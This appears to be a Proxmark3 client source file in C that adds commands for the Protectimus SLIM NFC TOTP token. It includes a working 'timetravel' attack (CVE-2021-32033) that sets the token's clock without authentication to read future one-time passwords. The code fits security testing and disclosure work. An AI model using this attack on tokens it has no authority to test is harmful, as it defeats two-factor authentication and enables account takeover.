//-----------------------------------------------------------------------------
// Copyright (C) Proxmark3 contributors. See AUTHORS.md for details.
//
// This program is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// This program is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// See LICENSE.txt for the text of the license.
//-----------------------------------------------------------------------------
// High frequency Protectimus SLIM NFC TOTP token commands
//-----------------------------------------------------------------------------

#include "cmdhfprotectimus.h"

#include <string.h>
#include <time.h>
#include "cliparser.h"
#include "cmdparser.h"      // command_t
#include "comms.h"
#include "cmdhf14a.h"       // SelectCard14443A_4, ExchangeAPDU14a
#include "cmdtrace.h"
#include "commonutil.h"     // Uint4byteToMemBe
#include "ui.h"
#include "util.h"
#include "util_posix.h"     // msleep

// frame: 86 len cmd data xor, answered with AA. len = cmd + data + xor
#define PROTECTIMUS_REQ             0x86
#define PROTECTIMUS_RESP            0xAA
#define PROTECTIMUS_CMD_INFO        0x10
#define PROTECTIMUS_CMD_SETTIME     0x12
#define PROTECTIMUS_CMD_OTP         0x42

#define PROTECTIMUS_INFO_LEN        9
#define PROTECTIMUS_OTP_DIGITS      6
#define PROTECTIMUS_MAX_DATA        32
// answer 00 <status>, 02 bad checksum, 0B clock set refused (hardware 90)
#define PROTECTIMUS_CMD_STATUS      0x00
#define PROTECTIMUS_STATUS_REFUSED  0x0B

static int CmdHelp(const char *Cmd);

typedef struct {
    uint8_t raw[PROTECTIMUS_INFO_LEN];
    uint8_t interval;       // seconds, 0 if not known
} protectimus_info_t;

static uint8_t protectimus_xor(const uint8_t *d, size_t n) {
    uint8_t x = 0;
    for (size_t i = 0; i < n; i++) {
        x ^= d[i];
    }
    return x;
}

// resp gets the data between the command byte and the checksum
static int protectimus_exchange(uint8_t cmd, const uint8_t *data, uint8_t datalen, uint8_t *resp, uint8_t *resplen) {
    uint8_t tx[PROTECTIMUS_MAX_DATA + 4] = {0};
    if (datalen > PROTECTIMUS_MAX_DATA) {
        return PM3_EINVARG;
    }

    tx[0] = PROTECTIMUS_REQ;
    tx[1] = datalen + 2;
    tx[2] = cmd;
    if (datalen) {
        memcpy(tx + 3, data, datalen);
    }
    tx[3 + datalen] = protectimus_xor(tx + 2, datalen + 1);

    uint8_t rx[256] = {0};
    int rxlen = 0;
    int res = ExchangeAPDU14a(tx, datalen + 4, false, true, rx, sizeof(rx), &rxlen);
    if (res != PM3_SUCCESS) {
        return PM3_ECARDEXCHANGE;
    }
    PrintAndLogEx(DEBUG, "answer %s", sprint_hex_inrow(rx, rxlen));

    if (rxlen < 4 || rx[0] != PROTECTIMUS_RESP || rx[1] != rxlen - 2 || protectimus_xor(rx + 2, rxlen - 2) != 0) {
        return PM3_ESOFT;
    }

    if (rx[2] == PROTECTIMUS_CMD_STATUS && rxlen == 5) {
        PrintAndLogEx(DEBUG, "status %02X", rx[3]);
        if (rx[3] == PROTECTIMUS_STATUS_REFUSED) {
            return PM3_ENOTIMPL;
        }
        // a clock set has no data to return
        if (cmd != PROTECTIMUS_CMD_SETTIME) {
            return PM3_ESOFT;
        }
    } else if (rx[2] != cmd) {
        return PM3_ESOFT;
    }

    uint8_t n = rxlen - 4;
    if (n > *resplen) {
        return PM3_EOVFLOW;
    }
    memcpy(resp, rx + 3, n);
    *resplen = n;
    return PM3_SUCCESS;
}

// field left on when found
static int protectimus_select(iso14a_card_select_t *card, protectimus_info_t *info, bool wait) {
    if (wait) {
        PrintAndLogEx(INFO, "Press the button on the token. Press " _GREEN_("<Enter>") " to exit");
    }

    do {
        if (SelectCard14443A_4(false, false, card) == PM3_SUCCESS) {
            memset(info, 0, sizeof(protectimus_info_t));
            uint8_t n = sizeof(info->raw);
            int res = protectimus_exchange(PROTECTIMUS_CMD_INFO, NULL, 0, info->raw, &n);
            if (res == PM3_SUCCESS && n == sizeof(info->raw)) {
                if (info->raw[7] == 0x00) {
                    info->interval = 30;
                } else if (info->raw[7] == 0x10) {
                    info->interval = 60;
                }
                return PM3_SUCCESS;
            }
        }
        DropField();

        if (wait) {
            if (kbd_enter_pressed()) {
                return PM3_EOPABORTED;
            }
            msleep(300);
        }
    } while (wait);

    PrintAndLogEx(WARNING, "No Protectimus token found");
    PrintAndLogEx(HINT, "Hint: The token only answers after its button is pressed, try `" _YELLOW_("-w") "`");
    return PM3_ECARDEXCHANGE;
}

static int protectimus_read_otp(char *otp) {
    uint8_t arg = 0x00;
    uint8_t d[PROTECTIMUS_OTP_DIGITS] = {0};
    uint8_t n = sizeof(d);
    int res = protectimus_exchange(PROTECTIMUS_CMD_OTP, &arg, 1, d, &n);
    if (res != PM3_SUCCESS) {
        return res;
    }

    if (n != sizeof(d)) {
        return PM3_ESOFT;
    }

    for (uint8_t i = 0; i < n; i++) {
        if (d[i] > 9) {
            return PM3_ESOFT;
        }
        otp[i] = '0' + d[i];
    }
    otp[n] = '\0';
    return PM3_SUCCESS;
}

static int protectimus_settime(const protectimus_info_t *info, uint32_t t) {
    // 00 00 interval counter seconds_into_interval
    uint8_t d[8] = {0x00, 0x00, info->interval};
    Uint4byteToMemBe(d + 3, t / info->interval);
    d[7] = t % info->interval;

    uint8_t rx[PROTECTIMUS_MAX_DATA] = {0};
    uint8_t n = sizeof(rx);
    return protectimus_exchange(PROTECTIMUS_CMD_SETTIME, d, sizeof(d), rx, &n);
}

static void protectimus_print_time(const char *label, uint32_t t) {
    time_t tt = t;
    char s[32] = {0};
    strftime(s, sizeof(s), "%Y-%m-%d %H:%M:%S", localtime(&tt));
    PrintAndLogEx(SUCCESS, "%s" _YELLOW_("%s") " ( %u )", label, s, t);
}

// local time YYYY-MM-DDTHH:MM:SS, or unix time
static int protectimus_parse_time(const char *s, uint32_t *t) {
    struct tm tm;
    memset(&tm, 0, sizeof(tm));
    char tail = 0;
    int64_t v = -1;
    if (sscanf(s, "%4d-%2d-%2dT%2d:%2d:%2d%c", &tm.tm_year, &tm.tm_mon, &tm.tm_mday, &tm.tm_hour, &tm.tm_min, &tm.tm_sec, &tail) == 6) {
        if (tm.tm_mon < 1 || tm.tm_mon > 12 || tm.tm_mday < 1 || tm.tm_mday > 31 || tm.tm_hour > 23 || tm.tm_min > 59 || tm.tm_sec > 59) {
            return PM3_EINVARG;
        }
        tm.tm_year -= 1900;
        tm.tm_mon -= 1;
        tm.tm_isdst = -1;
        v = (int64_t)mktime(&tm);
    } else {
        long long u = -1;
        if (sscanf(s, "%lld%c", &u, &tail) == 1) {
            v = u;
        }
    }

    if (v < 0 || v > UINT32_MAX) {
        return PM3_EINVARG;
    }
    *t = (uint32_t)v;
    return PM3_SUCCESS;
}

static int CmdHFProtectimusInfo(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf protectimus info",
                  "Get info about a Protectimus SLIM NFC token\n"
                  "The token only answers after its button is pressed",
                  "hf protectimus info\n"
                  "hf protectimus info -w");

    void *argtable[] = {
        arg_param_begin,
        arg_lit0("w", "wait", "wait for token"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);
    bool wait = arg_get_lit(ctx, 1);
    CLIParserFree(ctx);

    iso14a_card_select_t card;
    protectimus_info_t info;
    int res = protectimus_select(&card, &info, wait);
    DropField();
    if (res != PM3_SUCCESS) {
        return res;
    }

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("Protectimus Token Information") " ---------------------");
    PrintAndLogEx(SUCCESS, "UID............ " _GREEN_("%s"), sprint_hex(card.uid, card.uidlen));
    PrintAndLogEx(SUCCESS, "Hardware....... " _YELLOW_("%02X"), info.raw[1]);
    PrintAndLogEx(SUCCESS, "Firmware....... " _YELLOW_("%02X.%02X"), info.raw[2], info.raw[3]);
    if (info.interval) {
        PrintAndLogEx(SUCCESS, "OTP interval... " _YELLOW_("%u") " s", info.interval);
    } else {
        PrintAndLogEx(SUCCESS, "OTP interval... n/a");
    }
    PrintAndLogEx(SUCCESS, "Clock.......... " _YELLOW_("%u") " s into the interval", info.raw[4]);
    PrintAndLogEx(SUCCESS, "Raw............ %s", sprint_hex(info.raw, sizeof(info.raw)));
    PrintAndLogEx(NORMAL, "");
    return PM3_SUCCESS;
}

static int CmdHFProtectimusOTP(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf protectimus otp",
                  "Read the current one-time password",
                  "hf protectimus otp\n"
                  "hf protectimus otp -w");

    void *argtable[] = {
        arg_param_begin,
        arg_lit0("w", "wait", "wait for token"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);
    bool wait = arg_get_lit(ctx, 1);
    CLIParserFree(ctx);

    iso14a_card_select_t card;
    protectimus_info_t info;
    int res = protectimus_select(&card, &info, wait);
    if (res != PM3_SUCCESS) {
        return res;
    }

    char otp[PROTECTIMUS_OTP_DIGITS + 1] = {0};
    res = protectimus_read_otp(otp);
    DropField();
    if (res != PM3_SUCCESS) {
        PrintAndLogEx(FAILED, "Reading the OTP ( " _RED_("fail") " )");
        return res;
    }
    PrintAndLogEx(SUCCESS, "OTP... " _GREEN_("%s"), otp);
    return PM3_SUCCESS;
}

static int CmdHFProtectimusSetTime(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf protectimus settime",
                  "Set the token clock, no authentication needed. Default is the current time",
                  "hf protectimus settime                          -> current time\n"
                  "hf protectimus settime -t 2029-01-01T13:37:00   -> local time\n"
                  "hf protectimus settime -t 1861965420            -> unix time");

    void *argtable[] = {
        arg_param_begin,
        arg_str0("t", "time", "<time>", "local YYYY-MM-DDTHH:MM:SS or unix time"),
        arg_lit0("w", "wait", "wait for token"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);
    char ts[32] = {0};
    int tslen = 0;
    CLIParamStrToBuf(arg_get_str(ctx, 1), (uint8_t *)ts, sizeof(ts) - 1, &tslen);
    bool wait = arg_get_lit(ctx, 2);
    CLIParserFree(ctx);

    uint32_t t = 0;
    if (tslen && protectimus_parse_time(ts, &t) != PM3_SUCCESS) {
        PrintAndLogEx(WARNING, "Invalid time `%s`", ts);
        return PM3_EINVARG;
    }

    iso14a_card_select_t card;
    protectimus_info_t info;
    int res = protectimus_select(&card, &info, wait);
    if (res != PM3_SUCCESS) {
        return res;
    }

    if (info.interval == 0) {
        DropField();
        PrintAndLogEx(FAILED, "Unknown OTP interval %02X", info.raw[7]);
        return PM3_ESOFT;
    }

    if (tslen == 0) {
        t = (uint32_t)time(NULL);
    }
    res = protectimus_settime(&info, t);
    DropField();
    if (res != PM3_SUCCESS) {
        PrintAndLogEx(FAILED, "Setting the clock ( " _RED_("%s") " )", (res == PM3_ENOTIMPL) ? "refused" : "fail");
        return res;
    }
    protectimus_print_time("Clock set... ", t);
    return PM3_SUCCESS;
}

static int CmdHFProtectimusTimeTravel(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf protectimus timetravel",
                  "Time traveler attack, SYSS-2021-007 / CVE-2021-32033\n"
                  "Sets the token clock, reads the OTP for that time and sets the clock back to the current time",
                  "hf protectimus timetravel -w -t 2029-01-01T13:37:00   -> local time\n"
                  "hf protectimus timetravel -w -t 1861965420            -> unix time");

    void *argtable[] = {
        arg_param_begin,
        arg_str1("t", "time", "<time>", "local YYYY-MM-DDTHH:MM:SS or unix time"),
        arg_lit0("w", "wait", "wait for token"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, false);
    char ts[32] = {0};
    int tslen = 0;
    CLIParamStrToBuf(arg_get_str(ctx, 1), (uint8_t *)ts, sizeof(ts) - 1, &tslen);
    bool wait = arg_get_lit(ctx, 2);
    CLIParserFree(ctx);

    uint32_t t = 0;
    if (protectimus_parse_time(ts, &t) != PM3_SUCCESS) {
        PrintAndLogEx(WARNING, "Invalid time `%s`", ts);
        return PM3_EINVARG;
    }

    iso14a_card_select_t card;
    protectimus_info_t info;
    int res = protectimus_select(&card, &info, wait);
    if (res != PM3_SUCCESS) {
        return res;
    }

    if (info.interval == 0) {
        DropField();
        PrintAndLogEx(FAILED, "Unknown OTP interval %02X", info.raw[7]);
        return PM3_ESOFT;
    }

    char otp[PROTECTIMUS_OTP_DIGITS + 1] = {0};
    int otp_res = protectimus_settime(&info, t);
    if (otp_res == PM3_ENOTIMPL) {
        DropField();
        PrintAndLogEx(FAILED, "Setting the clock ( " _RED_("refused") " )");
        return otp_res;
    }

    // a lost answer can still have moved the clock, so always restore
    if (otp_res == PM3_SUCCESS) {
        DropField();
        // a token still awake can show the old code
        PrintAndLogEx(INFO, "Press the button on the token, then press " _GREEN_("<Enter>"));
        while (kbd_enter_pressed() == false) {
            msleep(100);
        }
        otp_res = protectimus_select(&card, &info, true);
        if (otp_res == PM3_SUCCESS) {
            otp_res = protectimus_read_otp(otp);
        }
    }

    res = protectimus_settime(&info, (uint32_t)time(NULL));
    while (res != PM3_SUCCESS) {
        DropField();
        PrintAndLogEx(WARNING, "Token clock not restored yet");
        res = protectimus_select(&card, &info, true);
        if (res == PM3_EOPABORTED) {
            break;
        }
        if (res == PM3_SUCCESS) {
            res = (info.interval) ? protectimus_settime(&info, (uint32_t)time(NULL)) : PM3_ESOFT;
        }
    }
    DropField();

    if (otp_res == PM3_SUCCESS) {
        protectimus_print_time("Time.... ", t);
        PrintAndLogEx(SUCCESS, "OTP..... " _GREEN_("%s"), otp);
    } else {
        PrintAndLogEx(FAILED, "Reading the future OTP ( " _RED_("fail") " )");
    }

    if (res == PM3_SUCCESS) {
        PrintAndLogEx(SUCCESS, "Clock... restored");
    } else {
        PrintAndLogEx(WARNING, "Clock... " _RED_("not restored"));
        PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf protectimus settime -w") "`");
    }
    return (otp_res != PM3_SUCCESS) ? otp_res : res;
}

static int CmdHFProtectimusList(const char *Cmd) {
    return CmdTraceListAlias(Cmd, "hf protectimus", "14a");
}

static command_t CommandTable[] = {
    {"help",       CmdHelp,                    AlwaysAvailable, "This help"},
    {"list",       CmdHFProtectimusList,       AlwaysAvailable, "List ISO-14443A history"},
    {"----------", CmdHelp,                    AlwaysAvailable, "----------------------- " _CYAN_("Operations") " -----------------------"},
    {"info",       CmdHFProtectimusInfo,       IfPm3Iso14443a,  "Token information"},
    {"otp",        CmdHFProtectimusOTP,        IfPm3Iso14443a,  "Read the current one-time password"},
    {"settime",    CmdHFProtectimusSetTime,    IfPm3Iso14443a,  "Set the token clock"},
    {"timetravel", CmdHFProtectimusTimeTravel, IfPm3Iso14443a,  "Read the one-time password of another time"},
    {NULL, NULL, NULL, NULL}
};

static int CmdHelp(const char *Cmd) {
    (void)Cmd; // Cmd is not used so far
    CmdsHelp(CommandTable);
    return PM3_SUCCESS;
}

int CmdHFProtectimus(const char *Cmd) {
    clearCommandBuffer();
    return CmdsParse(CommandTable, Cmd);
}
